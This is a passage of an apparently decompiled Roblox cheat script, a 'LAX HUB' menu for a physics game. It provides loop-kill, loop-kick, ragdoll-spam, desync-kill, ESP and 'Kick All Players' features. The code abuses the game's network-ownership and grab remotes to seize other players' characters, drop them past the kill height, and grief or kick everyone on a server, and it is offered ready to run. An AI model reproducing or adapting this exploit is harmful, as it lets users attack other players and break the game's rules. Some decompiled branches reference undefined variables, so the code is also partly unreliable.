end

t1.value1:AddToggle("LoopKickV8", {
	Text = "Kick Loop VIII(Slient)",
	Default = false,
	Tooltip = "It’s generally not recommended unless your ping is extremely good."
})
t2.value8.LoopKickV8:OnChanged(function()
	local Value = t2.value8.LoopKickV8.Value

	if Value then
		Value = not t2.value11()
	end

	if Value then
		t2.value8.LoopKickV8:SetValue(false)
		t2.value1:Notify({
			Title = "LAX HUB",
			Description = "This is Premium!",
			Time = 0.5
		})

		return
	end

	local Value2 = t2.value8.LoopKickV8.Value

	if Value2 then
		Value2 = not t2.value55.Target
	end

	if Value2 then
		t2.value8.LoopKickV8:SetValue(false)
		t2.value1:Notify({
			Title = "Player Functions",
			Description = "First Select Target!",
			Time = 2
		})

		return
	end

	t2.value187 = t2.value8.LoopKickV8.Value

	local _ = t2.value8.LoopKickV8.Value

	if not t2.value187 then
		t2.value1:Notify({
			Title = "Player Functions",
			Description = "Kick Loop VIII OFF",
			Time = 1
		})

		return
	end

	table.clear(t2.value185)

	if not t2.value55.Target then
		t2.value194()
		t2.value1:Notify({
			Title = "Player Functions",
			Description = "Kick Loop VIII ON",
			Time = 1
		})

		return
	end

	local value185 = t2.value185
	local Name3 = t2.value55.Target.Name

	table.insert(value185, Name3)
	t2.value194()
	t2.value1:Notify({
		Title = "Player Functions",
		Description = "Kick Loop VIII ON",
		Time = 1
	})
end)
t1.value1:AddToggle("RagdollSpam", {
	Text = "Loop Ragdoll",
	Default = false,
	Tooltip = "Spam Ragdoll"
})
t2.value8.RagdollSpam:OnChanged(function()
	local Value = t2.value8.RagdollSpam.Value

	if not Value then
		if Value then
			t2.value8.RagdollSpam:SetValue(false)
			t2.value1:Notify({
				Title = "LAX HUB",
				Description = "This is Premium!",
				Time = 0.5
			})
		elseif t2.value8.RagdollSpam.Value then
			if t2.value59() then
				t2.value1:Notify({
					Title = "Player Functions",
					Description = "Loop Ragdoll ON",
					Time = 1
				})

				return
			else
				t2.value8.RagdollSpam:SetValue(false)

				return
			end
		else
			t2.value60()
			t2.value1:Notify({
				Title = "Player Functions",
				Description = "Loop Ragdoll OFF",
				Time = 1
			})

			return
		end

		return
	end

	Value = not t2.value11()

	if Value then
		t2.value8.RagdollSpam:SetValue(false)
		t2.value1:Notify({
			Title = "LAX HUB",
			Description = "This is Premium!",
			Time = 0.5
		})
	elseif t2.value8.RagdollSpam.Value then
		if t2.value59() then
			t2.value1:Notify({
				Title = "Player Functions",
				Description = "Loop Ragdoll ON",
				Time = 1
			})

			return
		else
			t2.value8.RagdollSpam:SetValue(false)

			return
		end
	else
		t2.value60()
		t2.value1:Notify({
			Title = "Player Functions",
			Description = "Loop Ragdoll OFF",
			Time = 1
		})

		return
	end
end)
t1.value1:AddDivider()
t28.Attack:AddRightGroupbox("Target List", "users"):AddDropdown("BlobmanTarget", {
	Values = t1.value2,
	Default = 1,
	Multi = false,
	Text = "Select Target",
	Tooltip = "Select Target Player!"
})

local BlobmanTarget = t2.value7.BlobmanTarget

function t1.value3()
	local Value = t2.value7.BlobmanTarget.Value
	local match = Value:match("%)(.+)$") or Value

	t2.value23.TargetName = match

	local v1491 = t2.value36:FindFirstChild(match)

	if not v1491 then
		return
	end

	t2.value23.Target = v1491
	t2.value23.FirstKillDone = false

	local value12 = t2.value1

	value12.Notify(value12, {
		Title = "Target List",
		Description = "Selected: " .. v1491.DisplayName,
		Time = 1
	})
end

BlobmanTarget:OnChanged(t1.value3)
t1.value3 = t28.Attack:AddRightGroupbox("Target Functions", "swords")
t2.value195 = {
	Target = nil,
	Looping = false,
	KillCount = 0
}
t2.value196 = nil

function t2.value196(p87)
	local Character = t2.value6.Character
	local HumanoidRootPart

	if Character then
		HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
	else
		HumanoidRootPart = Character
	end

	if not (Character and HumanoidRootPart) then
		return false
	end

	local HumanoidRootPart2 = p87:FindFirstChild("HumanoidRootPart")
	local Humanoid = p87:FindFirstChildOfClass("Humanoid")
	local Head = p87:FindFirstChild("Head")
	local Torso = p87:FindFirstChild("Torso") or p87:FindFirstChild("UpperTorso")

	if not (HumanoidRootPart2 and (Humanoid and Head)) then
		return false
	end

	local GrabEvents = t2.value2:FindFirstChild("GrabEvents")
	local v1500

	if GrabEvents then
		v1500 = GrabEvents.FindFirstChild(GrabEvents, "SetNetworkOwner")
	else
		v1500 = nil
	end

	if not v1500 then
		return false
	end

	local CFrame_ = HumanoidRootPart.CFrame
	local v1502 = true
	local tick_ = tick
	local v1504 = "DesyncVisual_" .. tostring(tick_())

	t2.value78:BindToRenderStep(v1504, Enum.RenderPriority.Camera.Value - 1, function()
		local Parent = v1502 and HumanoidRootPart

		if Parent then
			Parent = HumanoidRootPart.Parent
		end

		if not Parent then
			return
		end

		HumanoidRootPart.CFrame = CFrame_
	end)

	local v1506 = true

	task.spawn(function()
		while true do
			local Looping = v1506

			if Looping then
				Looping = t2.value195.Looping
			end

			if not Looping then
				return
			end

			local v1508 = HumanoidRootPart2

			if v1508 then
				v1508 = HumanoidRootPart
			end

			if v1508 and (HumanoidRootPart.Position - HumanoidRootPart2.Position).Magnitude > 20 then
				local networkPing = t2.value6:GetNetworkPing()
				local v1510 = HumanoidRootPart2.Position + HumanoidRootPart2.AssemblyLinearVelocity * (networkPing + 0.15)

				HumanoidRootPart.CFrame = CFrame.new(v1510) * HumanoidRootPart2.CFrame.Rotation
			end

			task.wait()
		end
	end)

	local now = tick()
	local v1512 = false

	while tick() - now < 1.5 and t2.value195.Looping do
		v1500:FireServer(Head, Head.CFrame)

		local PartOwner = Head:FindFirstChild("PartOwner")
		local isStringValue = PartOwner and PartOwner:IsA("StringValue")

		if isStringValue then
			isStringValue = PartOwner.Value == t2.value6.Name
		end

		if isStringValue then
			v1512 = true

			break
		end

		t2.value78.Heartbeat:Wait()
	end

	v1506 = false

	local v1515

	if v1512 then
		v1515 = Humanoid.Health > 0
	else
		v1515 = v1512
	end

	if v1515 then
		v1500:FireServer(Head, Head.CFrame)
		v1500:FireServer(Head, Head.CFrame)
		v1500:FireServer(Head, Head.CFrame)

		local v1516

		if Humanoid.BreakJointsOnDeath == true then
			v1516 = Humanoid.SeatPart == nil
		else
			v1516 = false
		end

		if v1516 then
			Humanoid.BreakJointsOnDeath = false
		end

		local BallSocketConstraint = Head:FindFirstChildOfClass("BallSocketConstraint")

		if BallSocketConstraint then
			BallSocketConstraint.Attachment0 = nil
		end

		local FallenPartsDestroyHeight = workspace.FallenPartsDestroyHeight
		local v1519 = FallenPartsDestroyHeight <= -50000 and -49999 or (FallenPartsDestroyHeight <= -100 and -99 or -100)

		if Torso then
			Torso.CFrame = CFrame.new(Torso.Position.X, v1519, Torso.Position.Z)
		end
	end

	v1502 = false

	local function v1520()
		t2.value78:UnbindFromRenderStep(v1504)
	end

	pcall(v1520)
	HumanoidRootPart.CFrame = CFrame_

	return v1512
end
function t2.value197()
	t2.value195.KillCount = 0
	t2.value1:Notify({
		Title = "Desync Kill",
		Description = "Loop Kill Started",
		Time = 2
	})
	task.spawn(function()
		while true do
			while true do
				local Looping = t2.value195.Looping

				if Looping then
					Looping = t2.value195.Target
				end

				if not Looping then
					return
				end

				local Target = t2.value195.Target

				if not (Target and Target.Parent) then
					t2.value195.Looping = false

					return
				end

				local Character = Target.Character

				if Character then
					local Humanoid = Character:FindFirstChildOfClass("Humanoid")
					local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")

					if Humanoid then
						if HumanoidRootPart then
							HumanoidRootPart = Humanoid.Health > 0
						end
					else
						HumanoidRootPart = Humanoid
					end

					if HumanoidRootPart and t2.value196(Character) then
						t2.value195.KillCount = t2.value195.KillCount + 1
					end
				end

				if not t2.value195.Looping then
					return
				end

				local Character2 = Target.Character

				if not (Character2 and Character2:FindFirstChild("HumanoidRootPart")) then
					break
				end

				t2.value78.Heartbeat:Wait()
			end

			local u1527 = false
			local connection = v_u_1542.CharacterAdded:Connect(function(_)
				u1527 = true
			end)
			local connection2 = t2.value78.RenderStepped:Connect(function()
				if u1527 then
					return
				end

				local Character = v_u_1542.Character

				if Character then
					Character = Character:FindFirstChild("HumanoidRootPart")
				end

				if not Character then
					return
				end

				u1527 = true
			end)
			local Looping = u1527

			while true do
				local Looping2 = t2.value195.Looping

				if Looping2 then
					Looping2 = not Looping
				end

				if not Looping2 then
					break
				end

				local Character = v_u_1542.Character

				if Character then
					Character = Character:FindFirstChild("HumanoidRootPart")
				end

				if Character then
					u1527 = true
					Looping = u1527

					return
				end

				t2.value78.Heartbeat:Wait()

				continue
			end

			if connection then
				connection:Disconnect()
			end

			if connection2 then
				connection2:Disconnect()
			end

			if Looping then
				Looping = t2.value195.Looping
			end

			if Looping then
				local Character = v_u_1542.Character

				if Character and t2.value196(Character) then
					t2.value195.KillCount = t2.value195.KillCount + 1
				end
			end

			continue
		end
	end)
end
function t2.value198()
	t2.value195.Looping = false
end

t2.value199 = nil

function t1.value1()
	t2.value199.IsLooping = false

	if not t2.value199.Connection then
		return
	end

	t2.value199.Connection:Disconnect()
	t2.value199.Connection = nil
end

t2.value199 = {
	IsLooping = false,
	Connection = nil,
	FrameStep = 1,
	DropLockCF = nil
}
t2.value200 = t1.value1

function t1.value1()
	if t2.value199.Connection then
		t2.value199.Connection:Disconnect()
	end

	t2.value199.FrameStep = 1
	t2.value199.DropLockCF = nil
	t2.value199.Connection = t2.value78.Heartbeat:Connect(function()
		if not (t2.value199.IsLooping and t2.value23.Target) then
			return
		end

		local Character = t2.value6.Character

		if Character then
			Character = Character:FindFirstChild("HumanoidRootPart")
		end

		local Character2 = t2.value23.Target.Character
		local HumanoidRootPart

		if Character2 then
			HumanoidRootPart = Character2:FindFirstChild("HumanoidRootPart")
		else
			HumanoidRootPart = Character2
		end

		if Character2 then
			Character2 = Character2:FindFirstChildOfClass("Humanoid")
		end

		if not (Character and HumanoidRootPart) or (not Character2 or Character2.Health <= 0) then
			return
		end

		local v1538 = t2.value25()

		if v1538 then
			if (Character.Position - HumanoidRootPart.Position).Magnitude > 25 then
				local networkPing = t2.value6:GetNetworkPing()
				local v1540 = HumanoidRootPart.Position + HumanoidRootPart.Velocity * (networkPing + 0.15)

				Character.CFrame = CFrame.new(v1540) * HumanoidRootPart.CFrame.Rotation
				t2.value199.FrameStep = 1

				return
			end

			local RightDetector = v1538:FindFirstChild("RightDetector")

			if RightDetector then
				local RightWeld = RightDetector:FindFirstChild("RightWeld")
			end

			local BlobmanSeatAndOwnerScript = v1538:FindFirstChild("BlobmanSeatAndOwnerScript")
			local CreatureGrab, CreatureRelease

			if RightDetector then
			elseif v1566 then
				CreatureGrab = BlobmanSeatAndOwnerScript:FindFirstChild("CreatureGrab")
				CreatureRelease = BlobmanSeatAndOwnerScript:FindFirstChild("CreatureRelease")

				if CreatureGrab and CreatureRelease then
					t2.value199.DropLockCF = Character.CFrame * CFrame.new(0, 20, 0)

					if t2.value199.FrameStep == 1 then
						CreatureRelease:FireServer(v1562)
						HumanoidRootPart.CFrame = t2.value199.DropLockCF
						HumanoidRootPart.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
						HumanoidRootPart.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
						t2.value199.FrameStep = 2

						return
					elseif t2.value199.FrameStep == 2 then
						CreatureGrab:FireServer(RightDetector, HumanoidRootPart, v1562)
						t2.value199.FrameStep = 1

						return
					else
						return
					end
				else
					return
				end
			else
				return
			end

			local v1562_ = v1562 and BlobmanSeatAndOwnerScript

			if v1562_ then
				CreatureGrab = BlobmanSeatAndOwnerScript:FindFirstChild("CreatureGrab")
				CreatureRelease = BlobmanSeatAndOwnerScript:FindFirstChild("CreatureRelease")

				if CreatureGrab and CreatureRelease then
					t2.value199.DropLockCF = Character.CFrame * CFrame.new(0, 20, 0)

					if t2.value199.FrameStep == 1 then
						CreatureRelease:FireServer(v1562)
						HumanoidRootPart.CFrame = t2.value199.DropLockCF
						HumanoidRootPart.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
						HumanoidRootPart.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
						t2.value199.FrameStep = 2

						return
					elseif t2.value199.FrameStep == 2 then
						CreatureGrab:FireServer(RightDetector, HumanoidRootPart, v1562)
						t2.value199.FrameStep = 1

						return
					else
						return
					end
				else
					return
				end
			else
				return
			end
		end

		if not t2.value199.DropLockCF then
			return
		end

		local u1547 = true

		local function v1548()
			local isnetworkowner_ = isnetworkowner

			if type(isnetworkowner_) ~= "function" then
				return
			end

			u1547 = isnetworkowner(HumanoidRootPart)
		end

		pcall(v1548)

		if u1547 then
			HumanoidRootPart.CFrame = t2.value199.DropLockCF
			HumanoidRootPart.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
			HumanoidRootPart.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
		else
			t2.value199.DropLockCF = nil
		end
	end)
end

t2.value201 = t1.value1
t1.value3:AddToggle("LoopTargetToggle", {
	Text = "Loop Target Type",
	Default = false,
	Tooltip = "Toggle Loop Target"
})
t1.value1 = t1.value3.AddDropdown
t1.value2 = {
	"Loop kill/Blobman",
	"Loop kill/Owner",
	"Loop Kick /Owner",
	"Loop Kick/bypass/blobman",
	"Loop Lock/Blobman",
	"Loop kill/Desync"
}
t1.value1(t1.value3, "LoopTargetDropdown", {
	Values = t1.value2,
	Default = 1,
	Multi = false,
	Text = "Type"
})

function t1.value1(p88)
	local Character = t2.value6.Character

	if Character then
		Character = t2.value6.Character:FindFirstChild("HumanoidRootPart")
	end

	if not (p88 and Character) then
		return
	end

	local networkPing = t2.value6:GetNetworkPing()
	local v1552 = p88.Position + p88.Velocity * (networkPing + 0.15)

	Character.CFrame = CFrame.new(v1552) * p88.CFrame.Rotation
end

t2.value202 = false
t2.value203 = t1.value1

function t1.value1()
	local Character = t2.value6.Character
	local HumanoidRootPart

	if Character then
		HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
	else
		HumanoidRootPart = Character
	end

	if Character then
		Character = Character:FindFirstChildOfClass("Humanoid")
	end

	if not (HumanoidRootPart and Character) then
		return
	end

	local SeatPart = Character.SeatPart

	if not SeatPart or (not SeatPart.Parent or SeatPart.Parent.Name ~= "CreatureBlobman") then
		t2.value1:Notify({
			Title = "Kick All Players",
			Description = "First seat blobman!",
			Time = 2
		})

		return
	end

	local Parent = SeatPart.Parent
	local v1557 = Parent.FindFirstChild(Parent, "RightDetector")
	local RightWeld

	if v1557 then
		RightWeld = v1557:FindFirstChild("RightWeld")
	else
		RightWeld = v1557
	end

	local BlobmanSeatAndOwnerScript = Parent:FindFirstChild("BlobmanSeatAndOwnerScript")
	local v1560

	if v1557 then
		v1560 = RightWeld and BlobmanSeatAndOwnerScript
	else
		v1560 = v1557
	end

	if not v1560 then
		return
	end

	local v1561 = BlobmanSeatAndOwnerScript.FindFirstChild(BlobmanSeatAndOwnerScript, "CreatureGrab")
	local CreatureRelease = BlobmanSeatAndOwnerScript:FindFirstChild("CreatureRelease")
	local SetNetworkOwner_ = t2.value2:WaitForChild("GrabEvents"):WaitForChild("SetNetworkOwner")
	local DestroyGrabLine_ = t2.value2:WaitForChild("GrabEvents"):WaitForChild("DestroyGrabLine")
	local CFrame_ = HumanoidRootPart.CFrame
	local v1567, v1568, v1569 = ipairs(t2.value36:GetPlayers())
	local t42 = {}

	while true do
		local v1570

		v1569, v1570 = v1567(v1568, v1569)

		if not v1569 then
			break
		end

		local v1571

		if v1570 == t2.value6 then
			v1571 = false
		else
			v1571 = v1570.Character
		end

		if v1571 then
			local value202 = t2.value202

			if value202 then
				value202 = t2.value6:IsFriendsWith(v1570.UserId)
			end

			if not value202 then
				local HumanoidRootPart2 = v1570.Character:FindFirstChild("HumanoidRootPart")
				local Humanoid = v1570.Character:FindFirstChildOfClass("Humanoid")

				if HumanoidRootPart2 then
					if Humanoid then
						Humanoid = Humanoid.Health > 0
					end
				else
					Humanoid = HumanoidRootPart2
				end

				if Humanoid then
					table.insert(t42, HumanoidRootPart2)
				end
			end
		end
	end

	local v1575 = #t42

	if v1575 == 0 then
		return
	end

	local t43 = {}
	local connection = t2.value78.Heartbeat:Connect(function()
		for k, v in pairs(t43) do
			local Parent2

			if k then
				Parent2 = k.Parent
			else
				Parent2 = k
			end

			if Parent2 then
				k.CFrame = v
				k.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
				k.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
			else
				t43[k] = nil
			end
		end
	end)

	for _, v in ipairs(t42) do
		if (HumanoidRootPart.Position - v.Position).Magnitude > 20 then
			t2.value203(v)
			t2.value78.Heartbeat:Wait()
		end

		local now = tick()

		while tick() - now < 0.2 do
			v1561:FireServer(v1557, v, RightWeld)
			t2.value78.Heartbeat:Wait()
			CreatureRelease:FireServer(RightWeld)
			t43[v] = v.CFrame
			t2.value78.Heartbeat:Wait()
		end
	end

	HumanoidRootPart.CFrame = CFrame_
	task.wait(0.5)

	local v1584 = CFrame_.Position + Vector3.new(0, 10, 0)
	local n15 = 15
	local t44 = {}

	for i, v in ipairs(t42) do
		local v1589 = i / v1575 * 6.283185307179586
		local v1590 = math.cos(v1589) * n15
		local v1591 = math.sin(v1589) * n15
		local cFrame2 = CFrame.lookAt(v1584 + Vector3.new(v1590, 0, v1591), CFrame_.Position)

		t44[v] = cFrame2
		t43[v] = cFrame2
	end

	task.wait(0.2)
	task.spawn(function()
		for _ = 1, 5 do
			for _, v in ipairs(t42) do
				task.spawn(function()
					local Parent2 = v and v.Parent

					if Parent2 then
						Parent2 = t44[v]
					end

					if not Parent2 then
						return
					end

					SetNetworkOwner_:FireServer(v, t44[v])
					DestroyGrabLine_:FireServer(v)
					v1561:FireServer(v1557, HumanoidRootPart, RightWeld)
					v1561:FireServer(v1557, v, RightWeld)
				end)
			end

			task.wait()
		end

		task.wait(1)

		if not connection then
			t2.value1:Notify({
				Title = "Kick All Players",
				Description = "Kick completed!",
				Time = 2
			})

			return
		end

		connection:Disconnect()
		t2.value1:Notify({
			Title = "Kick All Players",
			Description = "Kick completed!",
			Time = 2
		})
	end)
end

t2.value204 = t1.value1
t1.value3:AddButton({
	Text = "Kick All Players",
	Func = function()
		t2.value1:Notify({
			Title = "Kick All Players",
			Description = "Running..",
			Time = 2
		})
		task.spawn(t2.value204)
	end,
	Tooltip = "Kick everyone on the server"
})
t1.value3:AddToggle("FriendWhitelistToggle", {
	Text = "Whitelist",
	Default = false,
	Tooltip = "Exclude friends"
})
t1.value1 = t2.value8.FriendWhitelistToggle

function t1.value3()
	t2.value202 = t2.value8.FriendWhitelistToggle.Value

	if t2.value202 then
		t2.value1:Notify({
			Title = "Whitelist",
			Description = "Exclude friends",
			Time = 2
		})
	else
		t2.value1:Notify({
			Title = "Whitelist",
			Description = "attacks everyone",
			Time = 2
		})
	end
end

t1.value1:OnChanged(t1.value3)
t1.value1 = t2.value7.LoopTargetDropdown

function t1.value3()
	local LoopTargetToggle = t2.value8.LoopTargetToggle

	if LoopTargetToggle then
		LoopTargetToggle = t2.value8.LoopTargetToggle.Value
	end

	if not LoopTargetToggle then
		return
	end

	t2.value8.LoopTargetToggle:SetValue(false)
	t2.value1:Notify({
		Title = "type changed",
		Description = "system off",
		Time = 2
	})
end

t1.value1:OnChanged(t1.value3)
t1.value1 = t2.value8.LoopTargetToggle
t1.value2 = t1.value1.OnChanged

function t1.value3()
	if not t2.value8.LoopTargetToggle.Value then
		t2.value32()
		t2.value200()
		t2.value198()
		blobLoopT4 = false
		table.clear(t2.value69)

		if not getgenv().BlobKickOriginalCFrame then
			return
		end

		local Character = t2.value63.Character

		if Character then
			Character = Character:FindFirstChild("HumanoidRootPart")
		end

		if Character then
			Character.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
			Character.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
			Character.CFrame = getgenv().BlobKickOriginalCFrame
			Character.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
			Character.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
		end

		getgenv().BlobKickOriginalCFrame = nil

		return
	end

	local Value = t2.value7.LoopTargetDropdown.Value

	if Value == "Loop kill/Blobman" then
		if t2.value23.Target then
			if t2.value25() then
				t2.value23.LoopKill = true
				t2.value31()

				return
			else
				t2.value1:Notify({
					Title = "Blobman Kill",
					Description = "Mount Blobman First!",
					Time = 2
				})
				t2.value8.LoopTargetToggle:SetValue(false)

				return
			end
		else
			t2.value1:Notify({
				Title = "Blobman Kill",
				Description = "Select Target First!",
				Time = 2
			})
			t2.value8.LoopTargetToggle:SetValue(false)

			return
		end
	end

	if Value == "Loop kill/Owner" then
		if t2.value23.Target then
			table.clear(t2.value69)

			local value69 = t2.value69
			local Name3 = t2.value23.Target.Name

			table.insert(value69, Name3)
			t2.value76()

			return
		else
			t2.value1:Notify({
				Title = "Loop kill/Owner",
				Description = "Select Target First!",
				Time = 2
			})
			t2.value8.LoopTargetToggle:SetValue(false)

			return
		end
	end

	if Value == "Loop Kick /Owner" then
		if t2.value23.Target then
			table.clear(t2.value69)

			local value69 = t2.value69
			local Name3 = t2.value23.Target.Name

			table.insert(value69, Name3)
			t2.value77()

			return
		else
			t2.value1:Notify({
				Title = "Loop Kick /Owner",
				Description = "Select Target First!",
				Time = 2
			})
			t2.value8.LoopTargetToggle:SetValue(false)

			return
		end
	end

	if Value == "Loop Kick/bypass/blobman" then
	elseif Value == "Loop Lock/Blobman" then
		if t2.value23.Target then
			if t2.value25() then
				t2.value199.IsLooping = true
				t2.value201()

				return
			else
				t2.value1:Notify({
					Title = "Loop Lock",
					Description = "First Seat blobman",
					Time = 2
				})
				t2.value8.LoopTargetToggle:SetValue(false)

				return
			end
		else
			t2.value1:Notify({
				Title = "Loop Lock",
				Description = "First Select Target",
				Time = 2
			})
			t2.value8.LoopTargetToggle:SetValue(false)

			return
		end
	elseif Value == "Loop kill/Desync" then
		if t2.value23.Target then
			t2.value195.Target = t2.value23.Target
			t2.value195.Looping = true
			t2.value197()

			return
		else
			t2.value1:Notify({
				Title = "Desync Kill",
				Description = "First Select Target!",
				Time = 2
			})
			t2.value8.LoopTargetToggle:SetValue(false)

			return
		end
	else
		return
	end

	if not t2.value23.Target then
		t2.value1:Notify({
			Title = "Loop Kick/bypass/blobman",
			Description = "Select Target First!",
			Time = 2
		})
		t2.value8.LoopTargetToggle:SetValue(false)

		return
	end

	if not t2.value25() then
		t2.value1:Notify({
			Title = "Loop Kick",
			Description = "First Seat blobman",
			Time = 2
		})
		t2.value8.LoopTargetToggle:SetValue(false)

		return
	end

	blobLoopT4 = true
	table.clear(t2.value69)

	local value69 = t2.value69
	local Name3 = t2.value23.Target.Name

	table.insert(value69, Name3)

	local Character = t2.value63.Character

	if Character then
		Character = Character:FindFirstChild("HumanoidRootPart")
	end

	if not Character then
		loopPlayerBlobF4()

		return
	end

	getgenv().BlobKickOriginalCFrame = Character.CFrame
	loopPlayerBlobF4()
end

t1.value2(t1.value1, t1.value3)
t28.ESP:AddLeftGroupbox("ESP", "eye"):AddToggle("PLCDESP", {
	Text = "PCLD ESP",
	Default = false,
	Tooltip = "PlayerCharacterLocationDetector ESP"
})
t1.value1 = t2.value8.PLCDESP

function t1.value2()
	if t2.value8.PLCDESP.Value then
		Start_PLCD_ESP()
		t2.value1:Notify({
			Title = "ESP",
			Description = "PLCD ESP ON",
			Time = 1
		})
	else
		Stop_PLCD_ESP()
		t2.value1:Notify({
			Title = "ESP",
			Description = "PLCD ESP OFF",
			Time = 1
		})
	end
end

t1.value1:OnChanged(t1.value2)
t1.value3 = t28.Settings:AddLeftGroupbox("Menu", "wrench")
t2.value205 = {}
t2.value206 = nil
t1.value1 = t2.value36.PlayerRemoving
t1.value1:Connect(function(p89)
	local Value = t2.value8.KickAlarm and t2.value8.KickAlarm.Value

	if Value then
		Value = t2.value205[p89] == true
	end

	if not Value then
		t2.value205[p89] = nil

		return
	end

	local DisplayName = p89.DisplayName
	local _ = p89.Name
	local Sound = Instance.new("Sound")

	Sound.SoundId = "rbxassetid://134881862056957"
	Sound.Volume = 1
	Sound.Parent = game:GetService("SoundService")
	Sound:Play()
	Sound.Ended:Once(function()
		Sound:Destroy()
	end)

	local value12 = t2.value1

	value12.Notify(value12, {
		Title = "Kick Alarm",
		Description = DisplayName .. " has been kicked!",
		Time = 7
	})
	t2.value205[p89] = nil
end)
t1.value3:AddDropdown("BackgroundSelect", {
	Values = {
		"Default",
		"Mir Edition",
		"Ian Edition",
		"Mountain Edition",
		"Minecraft Edition"
	},
	Default = "Default",
	Text = "Background Image"
})
t1.value1 = t2.value7.BackgroundSelect
t1.value1:OnChanged(function()
	local Value = t2.value7.BackgroundSelect.Value
	local t45 = {
		Default = "rbxassetid://113045155501434",
		["Mir Edition"] = "rbxassetid://126482010938587",
		["Ian Edition"] = "rbxassetid://104751391411211",
		["Mountain Edition"] = "rbxassetid://139238223570039",
		["Minecraft Edition"] = "rbxassetid://100512024707798"
	}

	if not t45[Value] then
		return
	end

	t2.value109:SetBackgroundImage(t45[Value])
end)
t1.value3:AddToggle("KickAlarm", {
	Text = "Kick Alarm",
	Default = true,
	Tooltip = "Kick Alarm!"
})
t1.value1 = t2.value8.KickAlarm
t1.value1:OnChanged(function()
	if t2.value8.KickAlarm.Value then
		t2.value1:Notify({
			Title = "Kick Alarm",
			Description = "Kick Alarm : ON",
			Time = 1
		})
		t2.value206 = task.spawn(function()
			while t2.value8.KickAlarm.Value do
				local ipairs_ = ipairs
				local value36 = t2.value36

				for _, player in ipairs_(value36.GetPlayers(value36)) do
					local Character = player.Character

					if Character then
						local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")

						if HumanoidRootPart then
							t2.value205[player] = HumanoidRootPart.Anchored == true
						end
					end
				end

				task.wait(0.1)
			end
		end)

		return
	end

	t2.value1:Notify({
		Title = "Kick Alarm",
		Description = "Kick Alarm : OFF",
		Time = 1
	})

	if not t2.value206 then
		return
	end

	task.cancel(t2.value206)
end)
t1.value3:AddToggle("ShowKeybinds", {
	Text = "Show Keybind Menu",
	Default = false
})
t1.value3:AddToggle("ToggleSound", {
	Text = "Toggle Sound Effect",
	Default = true
})
t2.value8.ShowKeybinds:OnChanged(function()
	t2.value1.KeybindFrame.Visible = t2.value8.ShowKeybinds.Value
end)
t1.value3:AddLabel("Menu Keybind"):AddKeyPicker("MenuKeybind", {
	Default = "RightShift",
	NoUI = true,
	Text = "Menu keybind"
})
t1.value1 = t1.value3.AddButton

function t1.value2()
	_G.IsUnloading = true

	local TouchKill2 = t2.value8.TouchKill

	if TouchKill2 then
		TouchKill2 = t2.value8.TouchKill.Value
	end

	if TouchKill2 then
		t2.value8.TouchKill:SetValue(false)
	end

	local RealisticOcean = t2.value8.RealisticOcean

	if RealisticOcean then
		RealisticOcean = t2.value8.RealisticOcean.Value
	end

	if RealisticOcean then
		t2.value8.RealisticOcean:SetValue(false)
	end

	t2.value48()

	if _G.UnloadGucciV12 then
		_G.UnloadGucciV12()
	end

	t2.value62 = false

	if t2.value62 then
		task.spawn(function()
			local Map = workspace:WaitForChild("Map", 5)

			if Map then
				Map = Map:WaitForChild("Hole", 5)
			end

			if Map then
				Map = Map:WaitForChild("PoisonSmallHole", 5)
			end

			if Map then
				Map = Map:WaitForChild("ExtinguishPart", 5)
			end

			if not Map then
				return
			end

			while t2.value62 do
				local Character = t2.value37.Character

				if Character then
					Character = Character:FindFirstChild("Head")
				end

				if Character then
					Map.Transparency = 1
					Map.CastShadow = false

					if Map:FindFirstChild("Tex") then
						Map.Tex.Transparency = 1
					end

					Map.Size = Vector3.new(0, 0, 0)
					Map.CFrame = Character.CFrame
					task.wait()
					Map.CFrame = Character.CFrame * CFrame.new(0, 3, 0)
				end

				task.wait()
			end

			if not Map then
				return
			end

			Map.Size = Vector3.new(103.904, 7.5, 95.142)
			Map.CFrame = CFrame.new(157.075, -58.821, 287.346)
			Map.Transparency = 0.5
			Map.CastShadow = true

			if not Map:FindFirstChild("Tex") then
				return
			end

			Map.Tex.Transparency = 0
		end)
	end

	v281(false)
	v281(false)
	t2.value60()
	DeleteLocalT = false
	t2.value33(false)
	_G.AntiExplosionT = false

	if _G.AntiExplosionC then
		_G.AntiExplosionC:Disconnect()
		_G.AntiExplosionC = nil
	end

	if _G.AntiExplosionCharConn then
		_G.AntiExplosionCharConn:Disconnect()
		_G.AntiExplosionCharConn = nil
	end

	t2.value84()
	t2.value94()
	t2.value87()

	if t2.value44.Connection then
		t2.value44.Connection:Disconnect()
		t2.value44.Connection = nil
	end

	if t2.value6 then
		t2.value6.CameraMaxZoomDistance = 128
		t2.value6.DevCameraOcclusionMode = Enum.DevCameraOcclusionMode.Zoom
	end

	Stop_PLCD_ESP()
	t2.value32()

	if t2.value156 then
		t2.value156:Disconnect()
	end

	blobLoopT4 = false
	t2.value61.Enabled = false
	masslessT = false
	AntiBlobT = false

	if not getgenv().ToggleAntiRagdollMoment then
		t2.value1:Unload()

		return
	end

	getgenv().ToggleAntiRagdollMoment(false)
	t2.value1:Unload()
end

t1.value1(t1.value3, {
	Text = "Unload",
	Func = t1.value2
})
t1.value1 = t2.value1

local MenuKeybind = t2.value7.MenuKeybind

t1.value1.ToggleKeybind = MenuKeybind
v29:SetLibrary(t2.value1)
v32:SetLibrary(t2.value1)
v32:IgnoreThemeSettings()
v32:SetIgnoreIndexes({ "MenuKeybind" })
v29:SetFolder("FlingThings")
v32:SetFolder("FlingThings/configs")
v32:BuildConfigSection(t28.Settings)
v29:ApplyToTab(t28.Settings)
task.spawn(function()
	task.wait()

	if t2.value7.BackgroundColor then
		t2.value7.BackgroundColor:SetValueRGB(Color3.fromRGB(15, 15, 15))
	end

	if t2.value7.MainColor then
		t2.value7.MainColor:SetValueRGB(Color3.fromRGB(25, 25, 25))
	end

